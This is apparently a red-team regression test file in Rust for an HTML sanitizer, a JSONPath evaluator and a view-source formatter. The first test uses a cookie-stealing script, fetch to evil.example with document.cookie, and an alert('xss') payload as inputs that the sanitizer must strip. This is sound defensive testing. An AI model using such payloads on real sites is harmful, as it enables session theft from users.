use serde_json::json;
use singularity_page_tools::page_tools::{
    evaluate_jsonpath, format_view_source_html, sanitize_html_for_offline_archive,
};

#[test]
fn redteam_15_01_sanitize_html_strips_unclosed_and_self_closing_script_body() {
    let unclosed = "<p>Visible text</p><script>fetch('https://evil.example/?c='+document.cookie)";
    let clean_unclosed = sanitize_html_for_offline_archive(unclosed);
    assert!(
        clean_unclosed.contains("Visible text"),
        "safe paragraph content must be preserved"
    );
    assert!(
        !clean_unclosed.contains("fetch(") && !clean_unclosed.contains("document.cookie"),
        "REDTEAM-15-01: unclosed <script> body must be stripped to EOF, got {clean_unclosed:?}"
    );

    let self_closing = "<p>Visible</p><script/>alert('xss')</script>";
    let clean_self_closing = sanitize_html_for_offline_archive(self_closing);
    assert!(
        !clean_self_closing.contains("alert("),
        "REDTEAM-15-01: HTML5 <script/> is NOT self-closing; its script body must be stripped, got {clean_self_closing:?}"
    );
}

#[test]
fn redteam_15_06_jsonpath_bracket_key_with_closing_bracket_and_recursive_index() {
    let doc_bracket = json!({ "a]b": 42, "nested": { "a]b": 99 } });
    let res_bracket = evaluate_jsonpath(&doc_bracket, "$['a]b']");
    assert_eq!(
        res_bracket,
        vec![json!(42)],
        "REDTEAM-15-06: JSONPath $['a]b'] must honor quotes around ']' instead of terminating early, got {res_bracket:?}"
    );

    let doc_recursive = json!({
        "first": [10, 20],
        "nested": {
            "second": [30, 40]
        }
    });
    let res_recursive = evaluate_jsonpath(&doc_recursive, "$..[0]");
    assert!(
        res_recursive.contains(&json!(10)) && res_recursive.contains(&json!(30)),
        "REDTEAM-15-06: JSONPath $..[0] must descend recursively and collect index 0 of nested arrays, got {res_recursive:?}"
    );
}

fn assert_balanced_details(label: &str, html: &str) {
    let mut depth: isize = 0;
    let mut min_depth: isize = 0;
    let mut opens = 0usize;
    let mut closes = 0usize;
    let mut pos = 0usize;

    while pos < html.len() {
        let next_open = html[pos..].find("<details");
        let next_close = html[pos..].find("</details>");
        match (next_open, next_close) {
            (Some(o), Some(c)) if o < c => {
                opens += 1;
                depth += 1;
                pos += o + "<details".len();
            }
            (_, Some(c)) => {
                closes += 1;
                depth -= 1;
                min_depth = min_depth.min(depth);
                pos += c + "</details>".len();
            }
            (Some(o), None) => {
                opens += 1;
                depth += 1;
                pos += o + "<details".len();
            }
            (None, None) => break,
        }
    }

    assert!(
        min_depth >= 0 && depth == 0 && opens == closes,
        "REDTEAM-15-09 ({label}): format_view_source_html produced unbalanced <details> tags (opens={opens}, closes={closes}, final_depth={depth}, min_depth={min_depth})"
    );
}

#[test]
fn redteam_15_09_format_view_source_html_emits_balanced_details_tags() {
    let cases = [
        ("single-line-script", "<script>console.log(1)</script>"),
        ("unclosed-head", "<head>\n<title>Test</title>\n<body>Hi</body>"),
        ("header-tag-prefix", "<header>\n<h1>Title</h1>\n</header>"),
        ("orphan-close-script", "<p>Hello</p>\n</script>"),
    ];

    for (label, raw_html) in cases {
        let rendered = format_view_source_html("https://example.com/", raw_html);
        assert_balanced_details(label, &rendered);
    }
}
